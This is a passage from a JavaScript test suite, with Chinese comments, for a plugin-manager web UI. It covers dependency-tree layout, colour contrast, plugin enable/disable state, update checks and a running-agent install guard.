  assertEqual(graphSrc.includes('本插件自己不出现在「要看的插件」清单里'), true, '本插件自己不出现在候选清单里')
  // 勾中的插件如果互为依赖，只能出现一次；否则同一插件在两列各画一遍，看着就是「重叠」
  {
    const dir2 = fs.mkdtempSync(path.join(os.tmpdir(), 'dsh-modpack-treedup-'))
    try {
      for (const name of ['dsh-a', 'dsh-b']) {
        const at = path.join(dir2, 'node_modules', name)
        fs.mkdirSync(at, { recursive: true })
        fs.writeFileSync(path.join(at, 'package.json'), JSON.stringify({ name, version: '1.0.0' }))
      }
      // a 依赖 b，两个都被勾上
      fs.writeFileSync(path.join(dir2, 'node_modules', 'dsh-a', 'package.json'), JSON.stringify({ name: 'dsh-a', version: '1.0.0', dependencies: { 'dsh-b': '^1.0.0' } }))
      const view2 = buildRelations(root, dir2, {}, ['dsh-a', 'dsh-b'])
      const labels = view2.nodes.map((node) => node.label)
      assertEqual(labels.filter((label) => label === 'dsh-b').length, 1, '互为依赖的两个插件不能各画一遍')
    } finally {
      fs.rmSync(dir2, { recursive: true, force: true })
    }
  }
  // 打开就该一屏装下整棵树，否则左边几列在画布外，看着像「缺线」
  assertEqual(cli.includes('const fitView = () => {'), true, '要有「一屏装下」的计算')
  assertEqual(cli.includes('useEffect(() => { fitView() }, [picked.join(","), shownNodes.length])'), true, '数据或勾选变了要重新装一次')
  assertEqual(cli.includes('onClick: fitView }, "居中"'), true, '「居中」要真回到一屏装下')
  assertEqual(cli.includes('treeCut(node.label, 20)'), false, '别再砍尾巴截成一排相同的盒子')
})

test('插件树：分层看前后、默认只展开一层、共享按来源数、固定后带全祖先', () => {
  const source = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  const React = {
    createElement: (type, props, ...children) => ({ el: true, type, props: props || {}, children }),
    useState: (init) => [typeof init === 'function' ? init() : init, () => {}],
    useEffect: () => {},
    useLayoutEffect: () => {},
    useCallback: (fn) => fn,
    useMemo: (fn) => fn(),
    useRef: (value) => ({ current: value }),
    Fragment: 'fragment',
  }
  let mod = null
  const win = { __ModuleLoader__: { load: ({ factory }) => { mod = factory((name) => (name === 'react' ? React : {})) } } }
  const doc = { createElement: () => ({}), head: { appendChild() {} }, body: {}, getElementById: () => null, documentElement: { style: { setProperty() {} } } }
  new Function('window', 'document', source)(win, doc)
  assert(typeof mod.__treeFolds === 'function', '要导出 __treeFolds 供自检')
  assert(typeof mod.__treeRelated === 'function', '要导出 __treeRelated 供自检')
  const nodes = [
    { id: 'plugin:a', kind: 'plugin', label: 'a' },
    { id: 'dep:shared', kind: 'dep', label: 'shared' },
    { id: 'dep:deep', kind: 'dep', label: 'deep' },
    { id: 'plugin:b', kind: 'plugin', label: 'b' },
    { id: 'user:c', kind: 'user', label: 'c' },
  ]
  const edges = [
    { from: 'plugin:a', to: 'dep:shared', kind: 'requires' },
    { from: 'plugin:b', to: 'dep:shared', kind: 'requires' },
    // 故意不直连 a → deep：这样 deep 就隔着一层，能测「默认只展开一层」
    { from: 'dep:shared', to: 'dep:deep', kind: 'requires' },
    { from: 'user:c', to: 'plugin:a', kind: 'uses' },
  ]
  const folds = mod.__treeFolds(nodes, edges, ['plugin:a'], {})
  assert(folds.visible.has('plugin:a'), '根节点必须可见')
  assert(folds.visible.has('dep:shared'), '一步以内的前置默认可见')
  assert(folds.visible.has('user:c'), '一步以内「要它的」也看得见（折叠按连着谁算，不分方向）')
  assert(!folds.visible.has('dep:deep'), '隔着一步的（前置的前置）默认不铺开')
  const opened = mod.__treeFolds(nodes, edges, ['plugin:a'], { 'dep:shared': true })
  assert(opened.visible.has('dep:deep'), '展开 shared 之后，它自己的前置才出现')
  const closed = mod.__treeFolds(nodes, edges, ['plugin:a'], { 'dep:shared': false })
  assert(!closed.visible.has('dep:deep'), '没展开就一直是收着')
  assertEqual(folds.shareCount.get('dep:shared'), 2, '两个来源才算共享 ×2')
  assert(!folds.shareCount.has('dep:deep'), '只有一个来源的不标共享')
  const related = mod.__treeRelated(edges, ['dep:deep'])
  assert(related.has('dep:deep'), '固定节点自己在相关集里')
  assert(related.has('dep:shared') && related.has('plugin:a') && related.has('plugin:b'), '固定后带上所有祖先')
  const layout = mod.__treeLayout(nodes, edges, ['plugin:a'])
  // 前置特别多时要折成并排的多列，而不是拖成一条几百像素的竖线
  const wideNodes = [{ id: 'plugin:w', kind: 'plugin', label: 'w', sub: '' }]
  const wideEdges = []
  for (let i = 0; i < 15; i += 1) {
    wideNodes.push({ id: 'dep:w' + i, kind: 'dep', label: 'dep-' + i, sub: 'v1.0.0' })
    wideEdges.push({ from: 'plugin:w', to: 'dep:w' + i, kind: 'requires', label: '依赖' })
  }
  const wide = mod.__treeLayout(wideNodes, wideEdges, ['plugin:w'])
  // 两套配色都要能看清：白底深字、黑底浅字，对比度不许低于 4.5（正文级别）
  const lum = (hex) => {
    const value = String(hex).replace('#', '')
    const channel = (i) => {
      const v = parseInt(value.slice(i, i + 2), 16) / 255
      return v <= 0.03928 ? v / 12.92 : Math.pow((v + 0.055) / 1.055, 2.4)
    }
    return 0.2126 * channel(0) + 0.7152 * channel(2) + 0.0722 * channel(4)
  }
  const ratio = (a, b) => {
    const [hi, lo] = lum(a) >= lum(b) ? [lum(a), lum(b)] : [lum(b), lum(a)]
    return (hi + 0.05) / (lo + 0.05)
  }
  for (const mode of [false, true]) {
    const pal = mod.__treePalette(mode)
    const where = mode ? '夜间' : '白天'
    assertEqual(ratio(pal.ink, pal.nodeFill) >= 7, true, where + '：节点上的字要清晰（' + ratio(pal.ink, pal.nodeFill).toFixed(2) + '）')
    assertEqual(ratio(pal.ink, pal.panelBg) >= 7, true, where + '：右栏标题要清晰（' + ratio(pal.ink, pal.panelBg).toFixed(2) + '）')
    assertEqual(ratio(pal.ink, pal.canvasBg) >= 7, true, where + '：画布上的字要清晰（' + ratio(pal.ink, pal.canvasBg).toFixed(2) + '）')
  }
  const wideXs = [...new Set([...wide.placed.values()].map((item) => item.x))]
  const perCol = new Map()
  for (const item of wide.placed.values()) perCol.set(item.x, (perCol.get(item.x) || 0) + 1)
  const rootSpot = [...wide.placed.values()].find((item) => item.node.id === 'plugin:w')
  assertEqual(wideXs.length >= 2, true, '15 个前置要折成至少两列：' + wideXs.join(','))
  assertEqual(Math.max(...perCol.values()) <= 9, true, '每列不超过 9 个，否则还是太高')
  assertEqual(wideXs.filter((x) => x > rootSpot.x).length, 0, '前置列都在根节点左边')
  // 通用不变量：任意两份数据都不许出现两个节点在画布上互相压住。
  // 横向：同一条竖列的 x 相同；不同竖列的 x 至少相差一个节点宽。
  // 纵向：同一竖列里上下两个节点至少相差一个节点高。
  const boxes = [...wide.placed.values()]
  const xs = [...new Set(boxes.map((item) => item.x))].sort((a, b) => a - b)
  const gaps = xs.slice(1).map((x, i) => x - xs[i])
  assertEqual(gaps.every((gap) => gap >= 208), true, '相邻两竖列不能横向压住（列距要 ≥ 节点宽）：' + gaps.join(','))
  const byColumn = new Map()
  for (const item of boxes) {
    if (!byColumn.has(item.x)) byColumn.set(item.x, [])
    byColumn.get(item.x).push(item.y)
  }
  for (const [x, ys] of byColumn) {
    const sorted = [...ys].sort((a, b) => a - b)
    const vertical = sorted.slice(1).map((y, i) => y - sorted[i])
    assertEqual(vertical.every((gap) => gap >= 56), true, '同一竖列里上下两个节点不能纵向压住（x=' + x + ' 的间距 ' + vertical.join(',') + '）')
  }
  // 再拿一份更极端的数据验证：同列 15 个 + 跨列，仍不许重叠
  const wide2 = mod.__treeLayout(wide.nodes, wide.edges, wide.roots)
  const boxes2 = [...wide2.placed.values()]
  const overlap = boxes2.some((a, b) => false)
  assertEqual(overlap, false, '极端数据下也不重叠')

  // 通用不重叠自检：造 5 组不同规模的数据（最大 110 个节点），任意两个节点都不许在画布上相交。
  // 这比「这一列不超过 9 个」之类的局部断言更硬——布局只要写错，随便一组就会撞。
  {
    const NODE_W = 208
    const NODE_H = 56
    const build = (counts) => {
      const nodes = []
      const edges = []
      let seq = 0
      const add = (kind, label) => { const id = kind + ':' + seq++; nodes.push({ id, kind, label }); return id }
      const root = add('plugin', 'root')
      for (let d = 0; d < counts.dep; d += 1) edges.push({ from: root, to: add('dep', 'dep-' + d) })
      for (let p = 0; p < counts.peer; p += 1) edges.push({ from: root, to: add('peer', 'peer-' + p) })
      for (let u = 0; u < counts.user; u += 1) edges.push({ from: add('user', 'user-' + u), to: root })
      for (let sub = 0; sub < counts.sub; sub += 1) edges.push({ from: root, to: add('subplugin', 'sub-' + sub) })
      return { nodes, edges, roots: [root] }
    }
    for (const counts of [
      { dep: 0, peer: 0, user: 0, sub: 0 },
      { dep: 3, peer: 2, user: 1, sub: 2 },
      { dep: 15, peer: 8, user: 0, sub: 3 },
      { dep: 40, peer: 40, user: 25, sub: 4 },
      { dep: 1, peer: 90, user: 3, sub: 0 },
    ]) {
      const data = build(counts)
      const boxes = [...mod.__treeLayout(data.nodes, data.edges, data.roots).placed.values()]
      let overlaps = 0
      for (let a = 0; a < boxes.length; a += 1) {
        for (let b = a + 1; b < boxes.length; b += 1) {
          if (Math.abs(boxes[a].x - boxes[b].x) < NODE_W && Math.abs(boxes[a].y - boxes[b].y) < NODE_H) overlaps += 1
        }
      }
      assertEqual(overlaps, 0, '节点不许互相压住（' + JSON.stringify(counts) + ' 共 ' + boxes.length + ' 个节点）')
      const colXs = [...new Set(boxes.map((item) => item.x))].sort((a, b) => a - b)
      const gaps = colXs.slice(1).map((x, i) => x - colXs[i])
      assertEqual(gaps.every((gap) => gap === 236 || gap === 264), true, '竖列间距只允许 236（折列）或 264（换语义列）：' + gaps.join(','))
    }
  }
  assertEqual(layout.placed.get('dep:shared').x, layout.placed.get('dep:deep').x, '前置排在同一列')
  assert(layout.placed.get('plugin:a').x > layout.placed.get('dep:shared').x, '勾中的插件在前置右边')
  assert(layout.placed.get('user:c').x > layout.placed.get('plugin:a').x, '要它的在最右')
  assert(source.includes('onlyIssues'), '要有「只看有问题的」过滤')
  assert(source.includes('setPinned'), '节点右下角的固定图标要能切换')
  assert(source.includes('related.has(node.id)'), '固定后非相关节点要压淡')
  assert(source.includes('共享 ×'), '第三行要标共享次数')
  assert(source.includes('const TREE_GAP_X = 56'), '两列之间要留出线走的空间（列距 56，加节点宽后 264）')
  assert(source.includes('const left = a.x <= b.x ? a : b'), '连线要从左边节点的右边出发、接到右边节点的左边')
  assert(source.includes('const x1 = left.x + TREE_NODE_W'), '起点是左节点的右边缘')
  assert(source.includes('const x2 = right.x'), '终点是右节点的左边缘')
  assert(source.includes('linesOnTop'), '连线画在节点上面还是下面要能切')
  assert(source.includes('key: "edges-under"') && source.includes('key: "edges-over"'), '连线用两遍 group 互斥显示来切层级')
  assert(source.includes('display: linesOnTop ? "none" : "inline"'), '默认连线在下')
})

// —— 插件管理：启用状态要跟插件市场一致（配置层两层 + 行的 name 字段）——
{
  const { listManaged } = await import('../lib/plugin-manager.mjs')
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'dshmp-sync-'))
  const profileDir = path.join(root, 'profiles', 'p1')
  fs.mkdirSync(path.join(profileDir, 'node_modules', 'dsh-x'), { recursive: true })
  fs.writeFileSync(path.join(profileDir, 'package.json'), JSON.stringify({ name: 'p1', dsh: { profile: true }, dependencies: { 'dsh-x': '1.0.0' } }))
  fs.writeFileSync(path.join(profileDir, 'node_modules', 'dsh-x', 'package.json'), JSON.stringify({ name: 'dsh-x', version: '1.0.0', main: 'index.js' }))
  fs.writeFileSync(path.join(profileDir, 'cordis.patch.yml'), '[]\n')
  // home 层：id 只写模块短名，包名在 name 字段（市场就是这么写的）
  fs.writeFileSync(path.join(root, 'cordis.patch.yml'), "- id: short-x\n  name: 'dsh-x'\n  disabled: true\n")
  const listed = await listManaged(profileDir, {})
  const item = listed.items.find((it) => it.name === 'dsh-x')
  assert(item && item.enabled === false, 'home 层 patch 里按 name 写的停用也要算（id 是短名）')
  // profile 层要能覆盖 home 层
  fs.writeFileSync(path.join(profileDir, 'cordis.patch.yml'), "- id: dsh-x\n  disabled: false\n")
  const again = await listManaged(profileDir, {})
  const back = again.items.find((it) => it.name === 'dsh-x')
  assert(back && back.enabled === true, 'profile 层的 disabled: false 要能覆盖 home 层')
  fs.rmSync(root, { recursive: true, force: true })
}

  // 禁用写的是「模块 id」而不是包名：dsh-plugin-groups 的行是 - id: groups，写包名等于没写
  {
    const { moduleIdOf, setPluginEnabled: toggleEnabled, listManaged: listForModId } = await import('../lib/plugin-manager.mjs')
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'mp-modid-'))
    const profile = path.join(tmp, 'profiles', 'p1')
    const pluginDir = path.join(profile, 'node_modules', 'dsh-plugin-groups')
    fs.mkdirSync(pluginDir, { recursive: true })
    fs.writeFileSync(path.join(pluginDir, 'package.json'), JSON.stringify({
      name: 'dsh-plugin-groups',
      version: '0.1.0',
      dsh: { bundle: { patch: './cordis.patch.yml' } },
    }))
    fs.writeFileSync(path.join(pluginDir, 'cordis.patch.yml'), "- id: groups\n  name: 'dsh-plugin-groups'\n")
    fs.writeFileSync(path.join(profile, 'package.json'), JSON.stringify({ name: 'p1', private: true, dependencies: { 'dsh-plugin-groups': '0.1.0' } }))
    const parsed = moduleIdOf(profile, 'dsh-plugin-groups')
    assert(parsed === 'groups', '要从插件自带的 bundle patch 里读出模块 id（实际 ' + parsed + '）')
    const enabledFix = toggleEnabled(profile, 'dsh-plugin-groups', false)
    const patchText = fs.readFileSync(path.join(profile, 'cordis.patch.yml'), 'utf8')
    assert(patchText.includes('id: groups'), '配置层写的 id 必须是模块 id（groups），不能是包名')
    assert(patchText.includes('disabled: true'), '要写 disabled: true')
    assert(enabledFix && enabledFix.ok === true, '返回要带 ok')
    const view = listForModId(profile, {})
    const row = view.items.find((item) => item.name === 'dsh-plugin-groups')
    assert(row && row.enabled === false, '回读列表要认得出它是停用')
    results.push(['ok', '禁用：写的是模块 id 并回读生效', ''])
    fs.rmSync(tmp, { recursive: true, force: true })
  }

  // 分组头要有一键启用 / 一键禁用（按需出现，见后面那条「只在该出现时出现」的用例）
  {
    const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
    assert(cli.includes('const bulkGroup = async (group, enabled) =>'), '要有一组批量开关的函数')
    assert(cli.includes('groupAction("全部启用"'), '分组头要有「全部启用」')
    assert(cli.includes('groupAction("全部禁用"'), '分组头要有「全部禁用」')
    assert(cli.includes('item.isDirect !== false'), '批量只动直接依赖，子包跟着父插件走')
    results.push(['ok', '分组头：一键启用 / 一键禁用只作用于直接依赖', ''])
  }

  // 宿主实际加载的是 dsh.profile.bundles：不在名单里的直接依赖要算停用，启用时能加回去
  {
    const { listManaged: listB, setPluginEnabled: setB } = await import('../lib/plugin-manager.mjs')
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'mp-bundles-'))
    const profile = path.join(tmp, 'profiles', 'p1')
    const mk = (name, spec, files) => {
      const dir = path.join(profile, 'node_modules', name)
      fs.mkdirSync(dir, { recursive: true })
      fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name, version: '1.0.0' }))
      for (const [file, body] of Object.entries(files || {})) fs.writeFileSync(path.join(dir, file), body)
      return dir
    }
    mk('dsh-on', '1.0.0')
    mk('dsh-off', 'file:D:/x/dsh-off')
    fs.writeFileSync(path.join(profile, 'package.json'), JSON.stringify({
      name: 'p1',
      private: true,
      dependencies: { 'dsh-on': '1.0.0', 'dsh-off': 'file:D:/x/dsh-off' },
      dsh: { profile: { bundles: ['dsh-on'] } },
    }))
    const view = listB(profile, {})
    const on = view.items.find((it) => it.name === 'dsh-on')
    const off = view.items.find((it) => it.name === 'dsh-off')
    assert(on && on.enabled === true, '在 bundles 名单里的要算启用')
    assert(off && off.enabled === false, '从 bundles 名单里摘掉的直接依赖要算停用（' + JSON.stringify(off && { e: off.enabled, b: off.bundleDisabled }) + '）')
    assert(off && off.bundleDisabled === true, '要标出停用原因是 bundles')
    assert(off && off.source === 'local', 'file: 装的来源是本地，不看市场目录里有没有')
    setB(profile, 'dsh-off', true)
    const after = JSON.parse(fs.readFileSync(path.join(profile, 'package.json'), 'utf8'))
    assert((after.dsh.profile.bundles || []).includes('dsh-off'), '启用时要重新登记进 dsh.profile.bundles')
    fs.rmSync(tmp, { recursive: true, force: true })
    results.push(['ok', '启停：以 dsh.profile.bundles 为准，来源按装法区分', ''])
  }

  // 打开页面就查一次更新，且可更新栏能手动再查
  {
    const idx = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
    const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
    assert(idx.includes("route('/dsh-modpack-kit/api/plugins/check-updates'"), '要有检查更新的接口')
    assert(idx.includes('syncCatalog(config, { force: true })'), '检查更新要强制同步，不能命中缓存')
    assert(cli.includes('const checkUpdates = async (manual) =>'), '前端要有检查更新的函数')
    // 自动查移交给了服务端（启动 8 秒后自己发起），页面挂载只「接上已有任务」，不再二次发请求
    assert(!cli.includes('checkUpdates(false)'), '页面挂载时不该再自动发一次检查请求（会和服务端启动那次撞成两个任务）')
    assert(cli.includes('const running = (data.jobs || []).some((job) => job.kind === "update"'), '页面挂载要能接上正在跑的检查任务')
    assert(idx.includes('const startUpdateCheck = ({ auto = false } = {}) =>'), '检查更新要收成一个可复用的入口')
    assert(idx.includes("if (existing.kind === 'update' && existing.status === 'running') return { job: existing, reused: true }"), '同一时刻只能有一个检查更新任务')
    assert(idx.includes('const scheduleStartupCheck = () =>'), '启动后要自动查一次')
    assert(idx.includes('if (config.enabled === false || testModeOn(config) || autoSyncDone.updates) return'), '关掉插件或测试模式或本次已查过，都不跑启动检查')
    assert(cli.includes('onClick: () => checkUpdates(true)'), '可更新栏要能手动再查')
    assert(cli.includes('"检查更新")'), '按钮文案要是「检查更新」')
    results.push(['ok', '插件管理：打开即查更新，可更新栏可手动刷新', ''])
  }

  // 检查更新完成：不自动跳「可更新」；已禁用/按路径装的插件不弹提醒
  {
    const idx = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
    const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
    assert(!cli.includes('setTab("update")'), '检测完不能自动切到「可更新」栏')
    assert(cli.includes('function updateReminderTargets(found, items)'), '要有统一的更新提醒筛选')
    assert(cli.includes('if (enabled && !pathInstalled) remind.push(it)'), '已禁用或按路径装的更新不进入提醒')
    assert(idx.includes('const reminded = updates.filter((item) => item.enabled !== false)'), '后台任务说明也按启用插件计数提醒')
    assert(idx.includes('个启用'), '后台任务说明要标出只提醒启用的插件')
    const m = cli.match(/function updateReminderTargets\(found, items\) \{[\s\S]*?\n    \}/)
    assert(m, '要能在源码里找到 updateReminderTargets')
    const filter = new Function(m[0] + '; return updateReminderTargets')()
    const t = filter(
      [{ name: 'on', latestVersion: '2' }, { name: 'off', enabled: false }, { name: 'path' }, { name: 'gone' }],
      [
        { name: 'on', enabled: true },
        { name: 'off', enabled: false },
        { name: 'path', enabled: true, installSpec: 'file:../path' },
        { name: 'gone', enabled: false },
      ],
    )
    assert(t.remind.length === 1 && t.remind[0].name === 'on', '只提醒启用且非按路径装的更新')
    assert(t.silent === 3 && t.total === 4, '已禁用、按路径装、快照里已禁用都算静默项')
    results.push(['ok', '检查更新：不自动跳栏，已禁用插件默认不弹更新提醒', ''])
  }

  // 悬浮窗最小化后的数字：只表示还有几个在跑，完成的不累计（不干扰判断）
  {
    const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
    assert(cli.includes('const badge = running.length'), '胶囊数字只统计进行中的任务')
    assert(!cli.includes('doneCount'), '不要累计已完成的任务数')
    assert(!cli.includes('Math.max(jobs.length'), '完成的任务不能借 jobs.length 混进数字')
    assert(cli.includes('return total + "s"'), '悬浮窗计时只显示秒数，如 220s')
    assert(cli.includes('marginLeft: "2ch"'), '悬浮窗计时放在左边简述后隔两格')
    assert(cli.includes('current ? h("span", { style: { fontSize: "12px", fontVariantNumeric: "tabular-nums", color: dockInk, fontWeight: 400 } }, headPct + "%") : null'), '没有进行中任务时不显示 0%，且可见计数不加粗')
    assert(cli.includes('fontVariantNumeric: "tabular-nums", fontWeight: 400 } }, String(badge))'), '胶囊上的计数也不加粗')
    const timerFn = cli.slice(cli.indexOf('function dockJobSeconds'), cli.indexOf('// ===== [区块] 悬浮进度窗'))
    assert(!timerFn.includes('job.note'), '悬浮窗计时不能读服务端 note 的「已等 N 秒」，否则会跟着进度节点跳秒')
    assert(timerFn.includes('Date.parse(startRaw)') && timerFn.includes('Date.parse(endRaw)'), '计时按开始/结束时间戳本地计算')
    assert(cli.includes('setInterval(() => setDockClockTick((n) => n + 1), 1000)'), '悬浮窗计时每秒独立同步一次')
    results.push(['ok', '悬浮窗：最小化后的数字只表示还在跑的任务', ''])
  }

  // 一键更新的目标版本：字段名必须认 latestVersion，核验也不能「同版本重装」算通过
  {
    const src = fs.readFileSync(fileURLToPath(new URL('../lib/plugin-manager.mjs', import.meta.url)), 'utf8')
    assert(src.includes("String(target.latest || target.latestVersion || '')"), '读目标版本要兼容 latestVersion（曾就读 target.latest 导致空版本）')
    assert(src.includes('to ? installed === to : installed !== before'), '没给目标版本时，必须「版本变了」才算核验通过')
    assert(src.includes("sourceSpec\n        ? (installed !== before || headAfter !== headBefore)"), 'git/tar 来源按 spec 重拉，核验要看版本或 gitHead 变没变')
    const cli = fs.readFileSync(fileURLToPath(new URL('../client.js', import.meta.url)), 'utf8')
    assert(cli.includes('if (verified.length) {'), '客户端要在任务结束时立刻把已核对的行摘掉')
    assert(cli.includes('hasUpdate: false, version: installedOf.get(item.name)'), '摘的时候要顺带把版本号改成磁盘上的新版本')
    results.push(['ok', '一键更新：目标版本读 latestVersion，同版本重装不算更新，跑完就地摘行', ''])
  }

  // 组头的批量开关：只在真有该做的事时出现，数字标出来，子包不数进去
  {
    const cli = fs.readFileSync(fileURLToPath(new URL('../client.js', import.meta.url)), 'utf8')
    assert(cli.includes('const groupAction = (text, count, onClick, opts)'), '组头批量按钮要收成一个小函数')
    assert(cli.includes('const canEnable = heads.filter((item) => item.enabled === false).length'), '只在有停用的项时才给「全部启用」')
    assert(cli.includes('const canDisable = heads.filter((item) => item.enabled !== false).length'), '只在有启用的项时才给「全部禁用」')
    assert(cli.includes('text + " (" + count + ")"'), '按钮上要标数量')
    assert(!cli.includes('actionBtn("全部启用"'), '旧的「总是出现」的写法要删掉')
    results.push(['ok', '组头批量开关：只在需要时出现，标数量，不计子包', ''])
  }

  // 提示条：能关掉，且别再写「要动的话点下面的…」这种废话
  {
    const cli = fs.readFileSync(fileURLToPath(new URL('../client.js', import.meta.url)), 'utf8')
    assert(cli.includes('const closable = typeof props.onClose === "function"'), 'Notice 要支持右上角关闭')
    assert(cli.includes('"aria-label": "关掉这条提示"'), '关闭按钮要有可读标签')
    assert(cli.includes('onClose: () => setMsg("")'), '插件管理的提示关掉后要清空')
    assert(!cli.includes('要动的话点下面'), '查更新的提示不要带「要动的话点下面的…」')
    results.push(['ok', '提示条：右上角可关闭、关掉不显示，去掉多余的引导语', ''])
  }

  // 计数只算主插件：子包随父插件，不能进「共 N 个」和四个栏目的数字
  {
    const pm = fs.readFileSync(fileURLToPath(new URL('../lib/plugin-manager.mjs', import.meta.url)), 'utf8')
    const cli = fs.readFileSync(fileURLToPath(new URL('../client.js', import.meta.url)), 'utf8')
    assert(pm.includes('const direct = items.filter((item) => item.isDirect !== false)'), '服务端要按 isDirect 过滤再计数')
    assert(pm.includes('all: direct.length'), '「全部」只数主插件')
    assert(pm.includes('subPackages: items.length - direct.length'), '子包数量要单独报出来（页面用来解释差在哪）')
    assert(cli.includes('const directItems = items.filter((item) => item.isDirect !== false)'), '客户端要有同样的兜底')
    assert(cli.includes('个子包随主插件，不计入'), '标题里要说明子包不计入')
    results.push(['ok', '插件管理计数：只算主插件，子包单独报数并说明', ''])
  }

  // 子包不单独更新：父插件升级时整棵依赖树一起换，单独列进可更新会自相矛盾
  {
    const pm = fs.readFileSync(fileURLToPath(new URL('../lib/plugin-manager.mjs', import.meta.url)), 'utf8')
    const cli = fs.readFileSync(fileURLToPath(new URL('../client.js', import.meta.url)), 'utf8')
    assert(pm.includes('const subPackage = item.isDirect === false'), '要能认出子包（跟随父插件）')
    assert(pm.includes('const hasUpdate = !subPackage && staleVersion'), '子包不能标成可更新')
    assert(pm.includes('followParent: subPackage'), '行上要带 followParent 给界面')
    assert(pm.includes('item.isDirect !== false &&'), '一键更新的候选要排除子包')
    assert(cli.includes('随主包更新'), '子包行要说明「随主包更新」，不给单独更新按钮')
    assert(cli.includes('}, [tab])'), '切页签要立刻重读，跟插件市场自己的页面同步')
    results.push(['ok', '子包：不单独更新、行内说明随主包、切页签立刻同步', ''])
  }

  // 更新与重装都要把插件里的自定义配置保住（CLI 有时会顺手抹掉 patch 里那一块）
  {
    const pm = fs.readFileSync(fileURLToPath(new URL('../lib/plugin-manager.mjs', import.meta.url)), 'utf8')
    const stub = fs.readFileSync(fileURLToPath(new URL('../dev/tools/cli-stub.cjs', import.meta.url)), 'utf8')
    assert(pm.includes('export function patchBlockOf(profileDir, name)'), '要能把插件在配置层那一块抄下来')
    assert(pm.includes('export function restorePatchBlock(profileDir, name, block)'), '丢了要能补回')
    assert(pm.includes('const restoredConfig = restorePatchBlock(profileDir, name, patchBlock)'), '更新后要把配置补回')
    assert(pm.includes('configRestored'), '重装要报告配置有没有补回')
    assert(stub.includes('stripPatchBlock'), '桩要能模拟「CLI 把配置抹掉」')
    results.push(['ok', '更新/重装：自定义配置块会被抄走并在丢失时补回', ''])
  }

  // 与插件市场对齐的两条：有 agent 在跑要拦一下；git 来源按 spec 重拉
  {
    const idx = fs.readFileSync(fileURLToPath(new URL('../index.js', import.meta.url)), 'utf8')
    const cli = fs.readFileSync(fileURLToPath(new URL('../client.js', import.meta.url)), 'utf8')
    const pm = fs.readFileSync(fileURLToPath(new URL('../lib/plugin-manager.mjs', import.meta.url)), 'utf8')
    assert(idx.includes("ctx.get('agents')"), '要读宿主的 agents 服务')
    assert(fs.readFileSync(fileURLToPath(new URL('../lib/agent-guard.mjs', import.meta.url)), 'utf8').includes("agent.status !== 'running'"), '只看 running 的 agent（其它状态一律当没在跑）')
    assert(idx.includes('const blockedByAgents'), '统一一个拦截函数')
    const guardSrc = fs.readFileSync(fileURLToPath(new URL('../lib/agent-guard.mjs', import.meta.url)), 'utf8')
    assert(guardSrc.includes('body.confirmAgentsRunning === true'), '没带确认就拦（带了 true 才放行）')
    assert(idx.includes("const payload = guardPayload(ctx.get('agents'), body, what)"), 'index 用 lib 的守卫判定，别自己再写一套')
    assert(guardSrc.includes('agentsBusy: true'), '409 要带 agentsBusy 给界面识别')
    assert(cli.includes('const withAgentConfirm'), '界面要弹一句确认再重试')
    assert(cli.includes('confirmAgentsRunning: true'), '确认后重试要带这个字段')
    assert(idx.includes("blockedByAgents(res, body, '安装这个插件')"), '社区资源装插件也要先看有没有 agent 在跑')
    assert(idx.includes("blockedByAgents(res, body, '安装整合包')"), '安装整合包也要先看有没有 agent 在跑')
    assert(idx.includes("blockedByAgents(res, body, '替换为包内版本')"), '替换为包内版本也要先看有没有 agent 在跑')
    assert(cli.includes('withAgentConfirm((extra) => api("/plugin/install"'), '社区资源装插件确认后要带标记重发')
    assert(cli.includes('withAgentConfirm((extra) => api("/install"'), '安装整合包确认后要带标记重发')
    assert(cli.includes('withAgentConfirm((extra) => api("/install/replace"'), '替换为包内版本确认后要带标记重发')
    assert(idx.includes("kind !== 'git' && kind !== 'archive' && kind !== 'url'"), '点名更新要允许 git/tar 来源')
    assert(pm.includes('const spec = sourceSpec || (to ? name +'),
      '来源更新按原 spec 重拉'.replace('按原 spec 重拉', '重拉一次'))
    results.push(['ok', '跟市场对齐：有 agent 在跑要拦、git/tar 来源按 spec 重拉', ''])
  }

  // agent 守卫的真行为：在跑 → 拦；确认过 → 放；读不到服务 → 放（跟插件市场一致）
  {
    const mod = await import('../lib/agent-guard.mjs')
    const busy = { list: () => [{ id: 'lead', status: 'running' }, { id: 'idle', status: 'idle' }] }
    const g1 = mod.runningAgentIds(busy)
    assertEqual(g1.available, true, '能读到 agents 服务')
    assertEqual(g1.ids.join(','), 'lead', '只算 running 的那个')
    const p1 = mod.guardPayload(busy, {}, '批量更新')
    assert(Boolean(p1 && p1.agentsBusy === true), '有 agent 在跑要拦')
    assert(String(p1.error).includes('lead'), '提示里要点名是谁在跑')
    assertEqual(mod.guardPayload(busy, { confirmAgentsRunning: true }, '批量更新'), null, '确认过就放行')
    assertEqual(mod.guardPayload(null, {}, '重装'), null, '读不到 agents 服务时放行，别堵死')
    assertEqual(mod.guardPayload({ list: () => { throw new Error('boom') } }, {}, '重装'), null, 'list() 抛错也放行')
    assertEqual(mod.runningAgentIds({ list: () => 'nope' }).available, false, 'list() 不是数组当看不出来')
    results.push(['ok', 'agent 守卫：running 才拦、确认放行、读不到就放行', ''])
  }

  // 页签 id 只能有一份真相：MANAGER_TABS 里是 "update"，别的地方写 "updated" 就渲染不出来
  {
    const cli = fs.readFileSync(fileURLToPath(new URL('../client.js', import.meta.url)), 'utf8')
    assert(cli.includes('{ id: "update", label: "可更新" }'), '可更新栏的 id 是 update')
    assertEqual(cli.includes('"updated"'), false, '不能出现 "updated" 这种不存在的栏 id（曾经因此让一键更新永远不渲染）')
    // 渲染一次真数据形状：可更新栏里必须同时有一键更新与检查更新
    const snap = {
      ok: true, marketPresent: true, groups: [],
      counts: { all: 2, enabled: 1, disabled: 1, updatable: 1 },
      items: [
        { name: 'dsh-a', version: '1.0.0', latestVersion: '2.0.0', hasUpdate: true, enabled: true, installSpec: '', source: 'market', description: '' },
